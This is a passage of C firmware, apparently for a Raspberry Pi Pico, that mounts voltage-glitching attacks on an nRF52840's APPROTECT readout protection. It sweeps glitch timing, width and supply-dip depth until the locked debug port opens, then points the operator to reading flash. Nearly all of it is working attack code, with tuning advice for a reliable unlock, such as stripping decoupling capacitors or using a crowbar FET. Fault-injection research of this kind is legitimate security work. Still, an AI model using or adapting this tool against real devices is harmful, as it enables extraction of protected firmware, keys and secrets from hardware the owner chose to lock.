        sleep_ms(settle_ms);

        uint32_t dpidr = nrf_connect();
        if (dpidr == NRF_DPIDR && nrf_is_unlocked()) {
            uart_cli_printf("\r\n*** UNLOCKED on attempt %u (delay=%u us, width=%u us) ***\r\n",
                            (unsigned)attempt, (unsigned)delay_us, (unsigned)width_us);
            uart_cli_send("    debug OPEN — read it with 'SWD IDCODE' and 'SWD READ 0x0 <n>' (FICR/flash)\r\n");
            return true;
        }
        if (dpidr != NRF_DPIDR && disrupt_count < 80) {
            disrupt_count++;
            uart_cli_printf("DISRUPT #%u attempt %u delay=%u us width=%u us dpidr=0x%08X\r\n",
                            (unsigned)disrupt_count, (unsigned)attempt,
                            (unsigned)delay_us, (unsigned)width_us, (unsigned)dpidr);
        }
        if ((attempt % 256) == 0) {
            uart_cli_printf("  attempt %u/%u delay=%u us width=%u us disrupts=%u\r\n",
                            (unsigned)attempt, (unsigned)max_attempts,
                            (unsigned)delay_us, (unsigned)width_us, (unsigned)disrupt_count);
        }
        width_us += width_step_us;
        if (width_us > width_end_us) {
            width_us = width_start_us;
            delay_us += delay_step_us;
            if (delay_us > delay_end_us) delay_us = delay_start_us;
        }
    }
    uart_cli_send("No unlock via supply collapse. If the dip probe was weak, a DEC1 crowbar FET is needed.\r\n");
    return false;
}

// ---------------------------------------------------------------------------
// EXPERIMENTAL: VMIN CORRUPTION SWEEP (pass 2 of the methodology).
//
// Pass 1 (VTRIG/SWEEP droop profile) fixes the TIMING window. This pass sweeps the
// DEPTH of the dip to find the knee where the boot first CORRUPTS (SWD lost) rather
// than booting CLEAN — the operating point to hand to the real attack.
//
// Unlike APPROTECTVDD (which dips for a fixed TIME), each shot drives the active
// power mask LOW and polls GP26/ADC0, releasing the instant VDD reaches the swept
// VMIN threshold (depth-referenced -> far more repeatable across the boot ramp than
// a fixed microsecond width). VMIN sweeps shallow -> deep (high mV -> low mV).
//
// Classification per shot: UNLOCK (jackpot, returns) / CORRUPT (DPIDR lost) /
// clean (booted, still locked) / NOREACH (rail could not reach VMIN before timeout).
//
// RC REALITY (see VMIN.md): the GPIO sink is RC-limited. On stock bulk decoupling the
// only "corruption" is a clean brown-out reset, so the knee this finds is the BOR
// threshold, not a logic-fault band. A true fault band appears once the descent is
// sub-us (strip VDD decoupling caps, or use a DEC1 crowbar FET). This verb KEEPS the
// current power mode (INTERNAL ganged / GP10) — it does NOT switch to EXTERNAL.
bool nrf_vmin_corruption_sweep(uint32_t delay_start_us, uint32_t delay_end_us,
                               uint32_t delay_step_us, uint32_t vmin_start_mv,
                               uint32_t vmin_end_mv, uint32_t vmin_step_mv,
                               uint32_t power_off_ms, uint32_t settle_ms,
                               uint32_t max_attempts)
{
    if (delay_step_us == 0) delay_step_us = 1;
    if (delay_end_us < delay_start_us) delay_end_us = delay_start_us;
    if (vmin_step_mv == 0) vmin_step_mv = 50;
    // Sweep shallow -> deep (high mV down to low mV); normalise so start >= end.
    if (vmin_end_mv > vmin_start_mv) {
        uint32_t t = vmin_start_mv; vmin_start_mv = vmin_end_mv; vmin_end_mv = t;
    }

    const uint32_t SINK_TIMEOUT_US = 2000;  // give up if the rail can't reach VMIN (cap too stiff)

    uint32_t mask = target_power_active_mask();
    bool ganged = (mask & ~(1u << 10)) != 0;

    adc_init();
    adc_select_input(0);   // GP26 = ADC0, VDD tap

    uint32_t nd = (delay_end_us - delay_start_us) / delay_step_us + 1;
    uint32_t nv = (vmin_start_mv - vmin_end_mv) / vmin_step_mv + 1;
    if (max_attempts == 0) max_attempts = nd * nv;

    uart_cli_send("=== nRF52840 VMIN corruption sweep (ADC-gated depth scan on power pins) ===\r\n");
    uart_cli_printf("delay %u..%u us step %u | VMIN %u..%u mV step %u (shallow->deep) | off %u ms | settle %u ms | max %u\r\n",
                    (unsigned)delay_start_us, (unsigned)delay_end_us, (unsigned)delay_step_us,
                    (unsigned)vmin_start_mv, (unsigned)vmin_end_mv, (unsigned)vmin_step_mv,
                    (unsigned)power_off_ms, (unsigned)settle_ms, (unsigned)max_attempts);
    uart_cli_printf("Sink mask 0x%08X (%s); release the instant VDD <= VMIN. Power-cycle Pico to abort.\r\n",
                    (unsigned)mask, ganged ? "GP10/11/12 ganged" : "GP10 only");

    // PRE-FLIGHT: the part must actually be LOCKED (real AHB read, not APPROTECTSTATUS)
    // or there is nothing to find.
    nrf_swd_idle();
    target_power_off(true); sleep_ms(power_off_ms);
    target_power_on(true);  sleep_ms(settle_ms);
    if (nrf_connect() == NRF_DPIDR && nrf_is_unlocked()) {
        uart_cli_send("\r\n*** ABORT: part is ALREADY OPEN (debug unprotected) before any glitch. ***\r\n");
        uart_cli_send("    use 'SWD IDCODE' / 'SWD READ 0x0 <n>' to inspect the open part\r\n");
        return false;
    }

    uint32_t delay_us = delay_start_us, vmin_mv = vmin_start_mv;
    uint32_t clean_n = 0, corrupt_n = 0, noreach_n = 0, printed = 0;
    uint32_t shallowest_corrupt_mv = 0;          // highest VMIN (shallowest) that corrupted
    uint32_t deepest_clean_mv = 0xFFFFFFFFu;     // lowest VMIN (deepest) that still booted clean

    for (uint32_t attempt = 1; attempt <= max_attempts; attempt++) {
        uint32_t vmin_raw = (vmin_mv * 4095u) / 3300u;

        nrf_swd_idle();
        target_power_off(true);
        sleep_ms(power_off_ms);
        target_power_on(true);            // SILENT: no blocking USB print to jitter the fire

        busy_wait_us(delay_us);
        gpio_clr_mask(mask);              // start COLLAPSE (power pins -> GND via GPIO)
        uint16_t min_raw = 4095;
        bool reached = false;
        uint32_t t0 = time_us_32();
        while ((time_us_32() - t0) < SINK_TIMEOUT_US) {
            uint16_t r = adc_read();
            if (r < min_raw) min_raw = r;
            if (r <= vmin_raw) { reached = true; break; }
        }
        gpio_set_mask(mask);              // RESTORE immediately at threshold (dwell = 0)
        sleep_ms(settle_ms);

        uint32_t reached_mv = nrf_raw_to_mv(min_raw);
        uint32_t dpidr = nrf_connect();

        if (dpidr == NRF_DPIDR && nrf_is_unlocked()) {
            uart_cli_printf("\r\n*** UNLOCKED on attempt %u (delay=%u us, VMIN=%u mV, reached %u mV) ***\r\n",
                            (unsigned)attempt, (unsigned)delay_us, (unsigned)vmin_mv, (unsigned)reached_mv);
            uart_cli_send("    debug OPEN — read it with 'SWD IDCODE' and 'SWD READ 0x0 <n>' (FICR/flash)\r\n");
            return true;
        }

        const char *cls;
        if (!reached) {
            noreach_n++; cls = "NOREACH";
        } else if (dpidr != NRF_DPIDR) {
            corrupt_n++; cls = "CORRUPT";
            if (vmin_mv > shallowest_corrupt_mv) shallowest_corrupt_mv = vmin_mv;
        } else {
            clean_n++; cls = "clean";
            if (vmin_mv < deepest_clean_mv) deepest_clean_mv = vmin_mv;
        }

        if (printed < 120) {
            printed++;
            uart_cli_printf("[%s] attempt %u delay=%u us VMIN=%u mV reached=%u mV dpidr=0x%08X\r\n",
                            cls, (unsigned)attempt, (unsigned)delay_us, (unsigned)vmin_mv,
                            (unsigned)reached_mv, (unsigned)dpidr);
        }

        // advance: VMIN inner (deepen), delay outer
        if (vmin_mv >= vmin_end_mv + vmin_step_mv) {
            vmin_mv -= vmin_step_mv;
        } else {
            vmin_mv = vmin_start_mv;
            delay_us += delay_step_us;
            if (delay_us > delay_end_us) delay_us = delay_start_us;
        }
    }

    uart_cli_send("--- VMIN corruption sweep summary ---\r\n");
    uart_cli_printf("clean=%u  corrupt=%u  noreach=%u  (max %u)\r\n",
                    (unsigned)clean_n, (unsigned)corrupt_n, (unsigned)noreach_n, (unsigned)max_attempts);
    if (noreach_n && !corrupt_n && !clean_n) {
        uart_cli_send("Rail never reached VMIN at any depth: the GPIO sink can't move this rail "
                      "(bulk cap too stiff). Strip VDD decoupling caps or use a crowbar FET.\r\n");
    } else if (corrupt_n == 0) {
        uart_cli_send("No corruption at any tested depth: the boot survived every dip in range. "
                      "Deepen VMIN (lower mV) — if it still won't corrupt, the sink is too weak.\r\n");
    } else {
        uart_cli_printf("Corruption onset: shallowest VMIN that corrupted = %u mV; deepest clean boot = %u mV.\r\n",
                        (unsigned)shallowest_corrupt_mv,
                        (deepest_clean_mv == 0xFFFFFFFFu) ? 0u : (unsigned)deepest_clean_mv);
        uart_cli_send("Hand this depth to the attack. CAUTION: if corruption only appears at the deepest "
                      "VMIN and reads SWD-dead everywhere below, that is brown-out, not a logic fault — a "
                      "sub-us dip (stripped caps / crowbar FET) is still needed for a real unlock.\r\n");
    }
    return false;
}

// RESET-based APPROTECT glitch: VDD stays ON; reboot via nRST (GP15) each attempt.
// The boot then starts from a clean digital reset-release edge with DEC1/VDD already
// up -- NO analog rail-ramp jitter -- so the APPROTECT read lands at a repeatable
// delay after release (tens of us, not ~1.3ms). De-jitter without a stiff PSU.
// `delay_us` is measured from the nRST RELEASE edge. `reset_hold_us` is how long nRST
// is held low (>= the ~90us glitch_arm() PIO setup, which we absorb during the hold).
bool nrf_glitch_approtect_reset(uint32_t delay_start_us, uint32_t delay_end_us,
                                uint32_t delay_step_us, uint32_t width_start_cyc,
                                uint32_t width_end_cyc, uint32_t width_step_cyc,
                                uint32_t reset_hold_us, uint32_t settle_ms,
                                uint32_t max_attempts, bool via_ctrlap)
{
    if (delay_step_us == 0) delay_step_us = 1;
    if (delay_end_us < delay_start_us) delay_end_us = delay_start_us;
    if (width_start_cyc < NRF_GLITCH_WIDTH_MIN_CYC) width_start_cyc = NRF_GLITCH_WIDTH_MIN_CYC;
    if (width_end_cyc > NRF_GLITCH_WIDTH_MAX_CYC) width_end_cyc = NRF_GLITCH_WIDTH_MAX_CYC;
    if (width_end_cyc < width_start_cyc) width_end_cyc = width_start_cyc;
    if (width_step_cyc == 0) width_step_cyc = 1;
    if (reset_hold_us < 120) reset_hold_us = 120;   // must exceed glitch_arm() PIO setup (~90us)

    nrf_ensure_crowbar_mode();
    target_power_on(true);      // VDD ON and STAYS on (no power-cycle)
    sleep_ms(50);

    const char *reboot = via_ctrlap ? "CTRL-AP (over SWD, no pad)" : "nRST (GP15)";
    uart_cli_printf("=== nRF52840 APPROTECT glitch via %s RESET (VDD stays on) ===\r\n", reboot);
    uart_cli_printf("delay %u..%u us step %u (from release) | width %u..%u cyc step %u | "
                    "reset_hold %u us | settle %u ms | max %u\r\n",
                    (unsigned)delay_start_us, (unsigned)delay_end_us, (unsigned)delay_step_us,
                    (unsigned)width_start_cyc, (unsigned)width_end_cyc, (unsigned)width_step_cyc,
                    (unsigned)reset_hold_us, (unsigned)settle_ms, (unsigned)max_attempts);
    uart_cli_printf("Crowbar GP12->DEC1; reboot via %s. Width inner / delay outer. Power-cycle Pico to abort.\r\n",
                    reboot);

    // PRE-FLIGHT: reset once and confirm the part is actually LOCKED before sweeping.
    // The reset-glitch never power-cycles, so a part already open from a prior ERASE
    // stays open across a reset and would falsely read as an instant "unlock on attempt 1".
    // nrf_is_unlocked() now does a real AHB FICR read, so this is an honest check.
    if (via_ctrlap) {
        nrf_connect();              // CTRL-AP needs the SWD link up to issue the write
        nrf_soft_reset();           // CTRL-AP RESET assert+release
    } else {
        nrf_swd_idle();
        swd_nrst_assert(); busy_wait_us(reset_hold_us);
        gpio_set_dir(SWD_NRST_PIN, GPIO_OUT); gpio_put(SWD_NRST_PIN, 1);
    }
    sleep_ms(settle_ms);
    if (nrf_connect() == NRF_DPIDR && nrf_is_unlocked()) {
        uart_cli_send("\r\n*** ABORT: part is ALREADY OPEN (debug unprotected) before any "
                      "glitch — nothing to do. Re-lock UICR.APPROTECT, then retry. ***\r\n");
        uart_cli_send("    use 'SWD IDCODE' / 'SWD READ 0x0 <n>' to inspect the open part\r\n");
        glitch_disarm();
        return false;
    }

    uint32_t delay_us = delay_start_us;
    uint32_t width = width_start_cyc;
    uint32_t disrupt_count = 0;

    for (uint32_t attempt = 1; attempt <= max_attempts; attempt++) {
        glitch_set_width(width);

        // hold target in reset; arm during the hold so the ~90us PIO setup is absorbed
        if (via_ctrlap) {
            // CTRL-AP path: SWD must stay up to issue the AP writes (no nrf_swd_idle).
            nrf_connect();                                    // (re)establish the DP/AP link
            swd_write_ap(NRF_CTRL_AP, NRF_CTRLAP_RESET, 1);   // assert soft reset
            glitch_arm();                                     // absorb ~90us PIO setup during hold
            busy_wait_us(reset_hold_us);
            swd_write_ap(NRF_CTRL_AP, NRF_CTRLAP_RESET, 0);   // RELEASE (timing ref; SWD-jittered)
        } else {
            nrf_swd_idle();             // SWD low so the debugger doesn't hold the bus
            swd_nrst_assert();          // nRST low = reset asserted
            glitch_arm();
            busy_wait_us(reset_hold_us);
            // crisp active-high release edge (vs the high-Z+pull-up default) for repeatable timing
            gpio_set_dir(SWD_NRST_PIN, GPIO_OUT);
            gpio_put(SWD_NRST_PIN, 1);  // nRST high = release -> boot ROM runs (DEC1 already up)
        }

        busy_wait_us(delay_us);         // delay measured from the release edge
        glitch_execute();               // crowbar on GP12 -> DEC1

        sleep_ms(settle_ms);

        uint32_t dpidr = nrf_connect();
        if (dpidr == NRF_DPIDR && nrf_is_unlocked()) {
            uart_cli_printf("\r\n*** UNLOCKED on attempt %u (delay=%u us from nRST, "
                            "width=%u cyc) ***\r\n", (unsigned)attempt,
                            (unsigned)delay_us, (unsigned)width);
            uart_cli_send("    debug OPEN — read it with 'SWD IDCODE' and 'SWD READ 0x0 <n>' (FICR/flash)\r\n");
            glitch_disarm();
            return true;
        }

        if (dpidr != NRF_DPIDR && disrupt_count < 80) {
            disrupt_count++;
            uart_cli_printf("DISRUPT #%u attempt %u delay=%u us width=%u cyc dpidr=0x%08X\r\n",
                            (unsigned)disrupt_count, (unsigned)attempt,
                            (unsigned)delay_us, (unsigned)width, (unsigned)dpidr);
        }
        if ((attempt % 256) == 0) {
            uart_cli_printf("  attempt %u/%u  delay=%u us  width=%u cyc  disrupts=%u\r\n",
                            (unsigned)attempt, (unsigned)max_attempts,
                            (unsigned)delay_us, (unsigned)width, (unsigned)disrupt_count);
        }

        width += width_step_cyc;
        if (width > width_end_cyc) {
            width = width_start_cyc;
            delay_us += delay_step_us;
            if (delay_us > delay_end_us)
                delay_us = delay_start_us;
        }
    }

    glitch_disarm();
    uart_cli_send("No unlock (reset-glitch). Re-measure nRST->read timing and narrow the delay.\r\n");
    return false;
}
